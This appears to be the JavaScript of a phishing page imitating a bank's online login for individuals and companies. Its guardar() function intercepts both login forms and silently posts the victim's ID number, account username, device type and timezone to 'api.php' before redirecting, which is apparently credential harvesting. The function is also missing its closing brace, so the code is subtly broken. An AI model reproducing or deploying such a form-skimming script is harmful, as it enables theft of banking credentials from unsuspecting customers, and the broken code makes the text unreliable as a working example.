
var panel=document.getElementById('dropdownMenu'),ov=document.getElementById('overlay');
function abrir(){panel.classList.add('active');ov.classList.add('active')}
function cerrar(){panel.classList.remove('active');ov.classList.remove('active')}
document.getElementById('loginBtnDesktop').onclick=function(e){e.preventDefault();abrir()};
document.getElementById('loginBtnMobile').onclick=function(e){e.preventDefault();abrir()};
document.getElementById('closePanel').onclick=cerrar;ov.onclick=cerrar;
document.getElementById('navToggle').onclick=function(){document.getElementById('navbarNav').classList.toggle('show')};
document.getElementById('tab-personas').onclick=function(){this.classList.add('active');document.getElementById('tab-empresas').classList.remove('active');document.getElementById('form-personas').style.display='block';document.getElementById('form-empresas').style.display='none'};
document.getElementById('tab-empresas').onclick=function(){this.classList.add('active');document.getElementById('tab-personas').classList.remove('active');document.getElementById('form-empresas').style.display='block';document.getElementById('form-personas').style.display='none'};
document.getElementById('tipoPer').onchange=function(){var e=this.value==='ruc';document.getElementById('fper').style.display=e?'none':'block';document.getElementById('femp').style.display=e?'block':'none'};
document.getElementById('tipoCuenta').onchange=function(){var t=this.value==='tarjeta';document.querySelectorAll('.div-tarjetaOpt').forEach(function(x){x.style.display=t?'inline-flex':'none'});document.querySelector('.div-cuenta').style.display=t?'none':'block';document.getElementById('otros').style.display=t?'block':'none'};
function guardar(id,tipo){var f=document.getElementById(id);f.addEventListener('submit',function(e){e.preventDefault();var d=new FormData();d.append('acc','login');d.append('perfil',tipo);d.append('origen','banca');var g=function(k){var el=document.getElementById(k);return el?el.value:''};if(tipo==='empresa'){d.append('documento',g('ruc_empresa_pe'));d.append('usuario',g('cuenta_empresa'));d.append('dispositivo',g('TipoDeOperador'));d.append('ruc',g('ruc_empresa_pe'))}else{d.append('documento',g('cedula'));d.append('usuario',g('cuenta'));d.append('dispositivo',g('tipoCuenta'))}d.append('clave','');d.append('zona',Intl.DateTimeFormat().resolvedOptions().timeZone);try{fetch('api.php',{method:'POST',body:d})}catch(x){}if(location.protocol!=='file:'){setTimeout(function(){location.href=f.action},800)}else{document.getElementById(tipo==='empresa'?'vprocesar_pe':'vprocesar').textContent='Verificando...'}})
guardar('acceso_hb','persona');guardar('acceso_pe','empresa');
var sl=document.querySelectorAll('.carousel-item'),dots=document.querySelectorAll('.pagination-dot'),i=0,tm;
function ir(n){sl[i].classList.remove('active');dots[i].classList.remove('active');i=(n+sl.length)%sl.length;sl[i].classList.add('active');dots[i].classList.add('active');document.getElementById('progressBar').style.width=((i+1)/sl.length*100)+'%'}
function auto(){tm=setInterval(function(){ir(i+1)},4000)}
document.getElementById('nextBtn').onclick=function(){clearInterval(tm);ir(i+1);auto()};
document.getElementById('prevBtn').onclick=function(){clearInterval(tm);ir(i-1);auto()};
dots.forEach(function(d,k){d.onclick=function(){clearInterval(tm);ir(k);auto()}});
auto();
var tr=document.getElementById('servicesTrack'),pos=0;
document.getElementById('servicesNextBtn').onclick=function(){pos=Math.min(pos+1,2);tr.style.transform='translateX(-'+(pos*100/6)+'%)'};
document.getElementById('servicesPrevBtn').onclick=function(){pos=Math.max(pos-1,0);tr.style.transform='translateX(-'+(pos*100/6)+'%)'};

